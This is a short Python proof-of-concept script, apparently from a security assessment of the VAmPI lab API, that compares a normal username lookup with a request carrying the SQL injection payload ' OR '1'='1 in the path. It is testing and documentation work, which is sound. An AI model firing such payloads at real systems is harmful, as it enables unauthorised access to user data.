"""Manual proof of concept for F-04: SQL injection on GET /users/v1/{username}.

Compares a normal username lookup with a classic SQLi payload that makes
the underlying WHERE clause always true.

Usage:
    python poc/sqli_manual.py
"""

import os

import requests

BASE_URL = os.environ.get("VAMPI_URL", "http://localhost:5000").rstrip("/")
TIMEOUT = 10


def main() -> None:
    # 1. Log in to get a token
    login = requests.post(
        f"{BASE_URL}/users/v1/login",
        json={"username": "name1", "password": "pass1"},
        timeout=TIMEOUT,
    )
    headers = {"Authorization": f"Bearer {login.json()['auth_token']}"}

    # 2. A normal lookup for a username that does not exist
    normal = requests.get(f"{BASE_URL}/users/v1/doesnotexist123", headers=headers, timeout=TIMEOUT)
    print("Normal lookup status:", normal.status_code)
    print("Normal lookup result:", normal.text)

    # 3. A classic SQL injection payload in place of the username
    payload = "doesnotexist123' OR '1'='1"
    injected = requests.get(f"{BASE_URL}/users/v1/{payload}", headers=headers, timeout=TIMEOUT)
    print("\nInjected lookup status:", injected.status_code)
    print("Injected lookup result:", injected.text)


if __name__ == "__main__":
    main()
